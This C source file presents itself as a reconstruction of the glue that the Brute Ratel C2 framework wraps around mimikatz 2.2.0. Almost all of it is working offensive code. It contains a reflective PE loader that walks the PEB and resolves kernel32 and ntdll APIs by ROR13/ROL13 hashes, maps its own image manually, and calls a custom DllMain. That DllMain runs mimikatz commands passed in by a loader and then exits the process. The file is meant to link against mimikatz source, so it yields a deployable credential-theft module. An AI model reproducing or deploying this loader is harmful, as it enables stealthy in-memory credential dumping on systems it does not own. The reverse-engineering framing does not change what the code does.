/*
 * brc4_mimikatz_glue.c
 *
 * Source-level reconstruction of the two pieces added by Brute Ratel around
 * the upstream mimikatz 2.2.0 source in modules 22/23:
 *
 *   1. Export `_` (x86 RVA 0x6bad0 / x64 RVA 0x8394c): a self-contained
 *      reflective PE mapper.  It locates its own image, manually maps it with
 *      VirtualAlloc, fixes imports/relocations, flushes the instruction cache,
 *      sets section protections and calls the mapped image's DllMain with
 *      lpReserved = { old_pe_header - 0x80, argument }.
 *   2. Custom DllMain (x86 VA 0x1006bfcb): consumes the same two-pointer
 *      lpReserved structure, converts the command string to UTF-16, parses it
 *      with CommandLineToArgvW, runs each token through mimikatz_doLocal()
 *      (printing "\n[+] %s\n" before each), restores the code page and calls
 *      ExitProcess(0).
 *
 * The remaining ~2700 functions in the PE are upstream mimikatz 2.2.0 code
 * (see ../README.md).  They are declared extern here so this glue can be
 * compiled and linked against a mimikatz 2.2.0 source build.
 */
#include <windows.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <wchar.h>

/* Upstream mimikatz 2.2.0 entry points used by the Brute Ratel DllMain loop. */
extern BOOL mimikatz_initOrClean(BOOL init);
extern LONG mimikatz_doLocal(LPCWSTR cmdline);

#define BRC4_CMD_FAIL1 ((LONG)0xC000010AL) /* break condition in loop */
#define BRC4_CMD_FAIL2 ((LONG)0xC000004BL) /* break condition in loop */

typedef struct brc4_mimikatz_reserved {
    void *old_image_hint; /* original PE header pointer - 0x80 (unused by loop) */
    char *command;        /* ANSI command line passed by the xmodlib loader */
} brc4_mimikatz_reserved_t;

/* ------------------------------------------------------------------------- */
/* Custom DllMain body (x86 VA 0x1006bfcb).                                  */
/* ------------------------------------------------------------------------- */
static int brc4_run_commands(int argc, wchar_t **argv) {
    int i;
    LONG rc = 0;
    UINT old_cp;
    if (!argv || argc <= 0) return 0;
    old_cp = GetConsoleOutputCP();
    SetConsoleOutputCP(65001 /* CP_UTF8 */);
    mimikatz_initOrClean(TRUE);
    for (i = 0; i < argc; ++i) {
        if (rc == BRC4_CMD_FAIL1 || rc == BRC4_CMD_FAIL2) break;
        wprintf(L"\n[+] %s\n", argv[i]);
        rc = mimikatz_doLocal(argv[i]);
    }
    mimikatz_initOrClean(FALSE);
    SetConsoleOutputCP(old_cp);
    return 0;
}

static BOOL brc4_mimikatz_DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved) {
    (void)hinst;
    if (reason == DLL_PROCESS_ATTACH) {
        if (reserved) {
            brc4_mimikatz_reserved_t *args = (brc4_mimikatz_reserved_t *)reserved;
            char *cmd = args->command;
            wchar_t *wide = NULL;
            if (cmd) {
                size_t n = strlen(cmd);
                wide = (wchar_t *)calloc(n + 1, sizeof(wchar_t));
                if (wide) swprintf_s(wide, n + 1, L"%S", cmd);
                VirtualFree(args->command, 0, MEM_RELEASE);
            }
            VirtualFree(args->old_image_hint, 0, MEM_RELEASE);
            if (wide && *wide) {
                int argc = 0;
                wchar_t **argv = CommandLineToArgvW(wide, &argc);
                if (argv) {
                    brc4_run_commands(argc, argv);
                    LocalFree(argv);
                }
            }
            fflush(stdout);
            free(wide);
        }
        ExitProcess(0);
    }
    return TRUE;
}

#ifdef BRC4_GLUE_AS_DLLMAIN
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved) {
    return brc4_mimikatz_DllMain(hinst, reason, reserved);
}
#endif

/* ------------------------------------------------------------------------- */
/* Reflective self-map export `_` (x86 RVA 0x6bad0 / x64 RVA 0x8394c).       */
/* ------------------------------------------------------------------------- */
typedef struct {
    DWORD size;
    DWORD timestamp;
    DWORD major, minor;
    DWORD name;
    DWORD base;
    DWORD num_functions;
    DWORD num_names;
    DWORD addr_functions;
    DWORD addr_names;
    DWORD addr_ordinals;
} brc4_export_dir_t;

#ifdef _WIN64
#define BRC4_PEB_LDR_OFF   0x18u
#define BRC4_LDR_INMEM_OFF 0x20u
#define BRC4_ENTRY_DLLBASE 0x20u
#define BRC4_ENTRY_NAMELEN 0x48u
#define BRC4_ENTRY_NAMEBUF 0x50u
#else
#define BRC4_PEB_LDR_OFF   0x0cu
#define BRC4_LDR_INMEM_OFF 0x14u
#define BRC4_ENTRY_DLLBASE 0x10u
#define BRC4_ENTRY_NAMELEN 0x24u
#define BRC4_ENTRY_NAMEBUF 0x28u
#endif

static unsigned char *brc4_get_peb(void) {
#ifdef _WIN64
    unsigned char *p;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p));
    return p;
#else
    unsigned char *p;
    __asm__ __volatile__("movl %%fs:0x30, %0" : "=r"(p));
    return p;
#endif
}

/* Wide module-name hash: ROR13 over UTF-16LE bytes with lowercase folded to
 * uppercase (this yields 0x6a4abc5b for kernel32.dll, matching the binary). */
static uint32_t brc4_hash_module_wide(const unsigned char *buf, unsigned len) {
    uint32_t h = 0;
    unsigned i;
    for (i = 0; i < len; ++i) {
        unsigned char c = buf[i];
        uint32_t v = (h >> 13) | (h << 19);
        if (c >= 0x61u) v -= 32u;
        h = v + c;
    }
    return h;
}

/* ASCII export-name hash: ROL13 (same as ROR19 in the disassembly), signed
 * character added, original case. */
static uint32_t brc4_hash_api_name(const char *name) {
    uint32_t h = 0;
    const signed char *p = (const signed char *)name;
    while (*p) {
        h = (h << 13) | (h >> 19);
        h += (uint32_t)(int32_t)*p++;
    }
    return h;
}

static unsigned char *brc4_find_module_by_hash(uint32_t hash) {
    unsigned char *ldr = *(unsigned char **)(brc4_get_peb() + BRC4_PEB_LDR_OFF);
    unsigned char *entry;
    if (!ldr) return 0;
    entry = *(unsigned char **)(ldr + BRC4_LDR_INMEM_OFF);
    while (entry) {
        unsigned char *base = *(unsigned char **)(entry + BRC4_ENTRY_DLLBASE);
        unsigned short len = *(unsigned short *)(entry + BRC4_ENTRY_NAMELEN);
        unsigned char *buf = *(unsigned char **)(entry + BRC4_ENTRY_NAMEBUF);
        if (!base || !buf) return 0;
        if (brc4_hash_module_wide(buf, len) == hash) return base;
        entry = *(unsigned char **)entry;
    }
    return 0;
}

static void *brc4_find_export_hash(unsigned char *mod, uint32_t hash) {
    uint32_t pe_off, exp_rva, exp_size, n_names, i;
    unsigned char *pe, *exp;
    uint32_t *funcs;
    brc4_export_dir_t *ed;
    if (!mod || *(unsigned short *)mod != 0x5a4d) return 0;
    pe_off = *(uint32_t *)(mod + 0x3c);
    pe = mod + pe_off;
    if (*(uint32_t *)pe != 0x4550u) return 0;
    {
        unsigned short magic = *(unsigned short *)(pe + 24);
        uint32_t dd = (magic == 0x20b) ? 112u : 96u;
        exp_rva = *(uint32_t *)(pe + 24 + dd);
        exp_size = *(uint32_t *)(pe + 24 + dd + 4);
    }
    if (!exp_rva) return 0;
    exp = mod + exp_rva;
    ed = (brc4_export_dir_t *)exp;
    n_names = ed->num_names;
    funcs = (uint32_t *)(mod + ed->addr_functions);
    for (i = 0; i < n_names; ++i) {
        uint32_t name_rva = ((uint32_t *)(mod + ed->addr_names))[i];
        char *ename = (char *)(mod + name_rva);
        if (brc4_hash_api_name(ename) == hash) {
            unsigned short ord = ((unsigned short *)(mod + ed->addr_ordinals))[i];
            uint32_t rva = funcs[ord];
            return mod + rva;
        }
    }
    (void)exp_size;
    return 0;
}

static void *brc4_find_export_ordinal(unsigned char *mod, unsigned short ordinal) {
    uint32_t pe_off;
    unsigned char *pe;
    unsigned short magic;
    uint32_t dd, exp_rva;
    brc4_export_dir_t *ed;
    uint32_t *funcs;
    if (!mod || *(unsigned short *)mod != 0x5a4d) return 0;
    pe_off = *(uint32_t *)(mod + 0x3c);
    pe = mod + pe_off;
    if (*(uint32_t *)pe != 0x4550u) return 0;
    magic = *(unsigned short *)(pe + 24);
    dd = (magic == 0x20b) ? 112u : 96u;
    exp_rva = *(uint32_t *)(pe + 24 + dd);
    if (!exp_rva) return 0;
    ed = (brc4_export_dir_t *)(mod + exp_rva);
    if (ordinal < ed->base) return 0;
    funcs = (uint32_t *)(mod + ed->addr_functions);
    return mod + funcs[ordinal - ed->base];
}

/* Scan backwards from the current function address to the own MZ header. */
static unsigned char *brc4_find_own_base(void) {
    uintptr_t p = (uintptr_t)&brc4_find_own_base;
    unsigned char *q = (unsigned char *)(p & ~(uintptr_t)0xfff);
    while (q > (unsigned char *)0x10000) {
        if (*(unsigned short *)q == 0x5a4d) {
            uint32_t e = *(uint32_t *)(q + 0x3c);
            if (e >= 0x40 && e < 0x400 &&
                *(uint32_t *)(q + e) == 0x4550u &&
                *(unsigned short *)(q + e + 24) ==
                    (unsigned short)(sizeof(void *) == 8 ? 0x20b : 0x10b))
                return q;
        }
        q -= 0x1000;
    }
    return 0;
}

typedef void * (WINAPI *brc4_VirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL (WINAPI *brc4_VirtualProtect_t)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef HMODULE (WINAPI *brc4_LoadLibraryA_t)(LPCSTR);
typedef FARPROC (WINAPI *brc4_GetProcAddress_t)(HMODULE, LPCSTR);
typedef NTSTATUS (WINAPI *brc4_NtFlushInstructionCache_t)(HANDLE, PVOID, SIZE_T);

static DWORD brc4_section_protection(DWORD ch) {
    DWORD p = 0;
    if (ch & IMAGE_SCN_MEM_WRITE) p = PAGE_WRITECOPY;
    if (ch & IMAGE_SCN_MEM_READ) p = PAGE_READONLY;
    if ((ch & (IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_READ)) ==
        (IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_READ)) p = PAGE_READWRITE;
    if (ch & IMAGE_SCN_MEM_EXECUTE) p = PAGE_EXECUTE;
    if ((ch & (IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE)) ==
        (IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE)) p = PAGE_EXECUTE_WRITECOPY;
    if ((ch & (IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_EXECUTE)) ==
        (IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_EXECUTE)) p = PAGE_EXECUTE_READ;
    if ((ch & (IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_EXECUTE)) ==
        (IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_EXECUTE))
        p = PAGE_EXECUTE_READWRITE;
    return p;
}

__declspec(dllexport) uintptr_t WINAPI _(void *arg) {
    unsigned char *base = brc4_find_own_base();
    unsigned char *pe, *opt, *mapped, *sec;
    uint32_t pe_off, size_image, size_headers, entry_rva, size_opt;
    unsigned short nsec, magic;
    uintptr_t image_base;
    uint32_t dd;
    unsigned char *kernel32, *ntdll;
    brc4_VirtualAlloc_t pVirtualAlloc;
    brc4_VirtualProtect_t pVirtualProtect;
    brc4_LoadLibraryA_t pLoadLibraryA;
    brc4_GetProcAddress_t pGetProcAddress;
    brc4_NtFlushInstructionCache_t pNtFlushInstructionCache;
    brc4_mimikatz_reserved_t reserved;
    unsigned i;
    uintptr_t delta;
    uint32_t reloc_rva, import_rva;

    if (!base) return 0;
    pe_off = *(uint32_t *)(base + 0x3c);
    pe = base + pe_off;
    opt = pe + 24;
    magic = *(unsigned short *)opt;
    dd = (magic == 0x20b) ? 112u : 96u;
    size_image = *(uint32_t *)(opt + 56);
    size_headers = *(uint32_t *)(opt + 60);
    entry_rva = *(uint32_t *)(opt + 16);
    nsec = *(unsigned short *)(pe + 6);
    size_opt = *(unsigned short *)(pe + 20);
    image_base = (magic == 0x20b) ? *(uint64_t *)(opt + 24) : *(uint32_t *)(opt + 28);
    sec = opt + size_opt;

    kernel32 = brc4_find_module_by_hash(0x6a4abc5bu);
    ntdll = brc4_find_module_by_hash(0x3cfa685du);
    pLoadLibraryA = (brc4_LoadLibraryA_t)brc4_find_export_hash(kernel32, 0x3b8ff745u);
    pGetProcAddress = (brc4_GetProcAddress_t)brc4_find_export_hash(kernel32, 0x10d9d886u);
    pVirtualAlloc = (brc4_VirtualAlloc_t)brc4_find_export_hash(kernel32, 0x6aa1cce4u);
    pVirtualProtect = (brc4_VirtualProtect_t)brc4_find_export_hash(kernel32, 0x99eaaa33u);
    pNtFlushInstructionCache = (brc4_NtFlushInstructionCache_t)
        brc4_find_export_hash(ntdll, 0x57c5286bu);
    if (!pLoadLibraryA || !pGetProcAddress || !pVirtualAlloc ||
        !pVirtualProtect || !pNtFlushInstructionCache)
        return 0;

    mapped = (unsigned char *)pVirtualAlloc(0, size_image,
                                            MEM_COMMIT | MEM_RESERVE,
                                            PAGE_READWRITE);
    if (!mapped) return 0;
    memcpy(mapped, base, size_headers);
    for (i = 0; i < nsec; ++i) {
        unsigned char *s = sec + i * 40u;
        uint32_t vsize = *(uint32_t *)(s + 8);
        uint32_t va = *(uint32_t *)(s + 12);
        uint32_t raw_size = *(uint32_t *)(s + 16);
        uint32_t raw_ptr = *(uint32_t *)(s + 20);
        (void)vsize;
        if (raw_size)
            memcpy(mapped + va, base + raw_ptr, raw_size);
    }

    /* Resolve imports in the mapped copy (original walks the mapped image). */
    import_rva = *(uint32_t *)(opt + dd + 8);
    if (import_rva) {
        unsigned char *desc = mapped + import_rva;
        while (*(uint32_t *)desc) {
            uint32_t oft = *(uint32_t *)(desc + 0);
            uint32_t name_rva = *(uint32_t *)(desc + 12);
            uint32_t ft = *(uint32_t *)(desc + 16);
            unsigned char *hmod = (unsigned char *)pLoadLibraryA((char *)(mapped + name_rva));
            uint32_t *in_thunk = (uint32_t *)(mapped + (oft ? oft : ft));
            uintptr_t *out_thunk = (uintptr_t *)(mapped + ft);
            while (*in_thunk) {
                uintptr_t val = *in_thunk++;
                if (val & (sizeof(void *) == 8 ? 0x8000000000000000ull : 0x80000000u)) {
                    unsigned short ord = (unsigned short)(val & 0xffffu);
                    *out_thunk++ = (uintptr_t)brc4_find_export_ordinal(hmod, ord);
                } else {
                    char *fname = (char *)(mapped + val + 2);
                    *out_thunk++ = (uintptr_t)pGetProcAddress((HMODULE)hmod, fname);
                }
            }
            desc += 20;
        }
    }

    /* Apply base relocations. */
    reloc_rva = *(uint32_t *)(opt + dd + 40);
    delta = (uintptr_t)mapped - image_base;
    if (reloc_rva && delta) {
        unsigned char *rel = mapped + reloc_rva;
        for (;;) {
            uint32_t page = *(uint32_t *)(rel + 0);
            uint32_t bsize = *(uint32_t *)(rel + 4);
            uint32_t j;
            if (!page || !bsize) break;
            for (j = 8; j + 1 < bsize; j += 2) {
                unsigned short e = *(unsigned short *)(rel + j);
                unsigned type = e >> 12;
                unsigned off = e & 0xfffu;
                unsigned char *target = mapped + page + off;
                if (type == 1) {
                    *(uint16_t *)target = (uint16_t)(*(uint16_t *)target + (delta >> 16));
                } else if (type == 2 || type == 3) {
                    *(uint32_t *)target = (uint32_t)(*(uint32_t *)target + delta);
                } else if (type == 10) {
                    *(uint64_t *)target = (uint64_t)(*(uint64_t *)target + delta);
                }
            }
            rel += bsize;
        }
    }

    pNtFlushInstructionCache((HANDLE)-1, 0, 0);

    for (i = 0; i < nsec; ++i) {
        unsigned char *s = sec + i * 40u;
        uint32_t vsize = *(uint32_t *)(s + 8);
        uint32_t va = *(uint32_t *)(s + 12);
        uint32_t ch = *(uint32_t *)(s + 36);
        DWORD oldp = 0;
        pVirtualProtect(mapped + va, vsize, brc4_section_protection(ch), &oldp);
    }

    reserved.old_image_hint = (void *)((uintptr_t)pe - 0x80);
    reserved.command = (char *)arg;
    return (uintptr_t)((BOOL (WINAPI *)(void *, DWORD, void *))(mapped + entry_rva))
        (mapped, DLL_PROCESS_ATTACH, &reserved);
}

#ifdef BRC4_GLUE_TEST_STUBS
BOOL mimikatz_initOrClean(BOOL init) { (void)init; return TRUE; }
LONG mimikatz_doLocal(LPCWSTR cmdline) { (void)cmdline; return 0; }
#endif
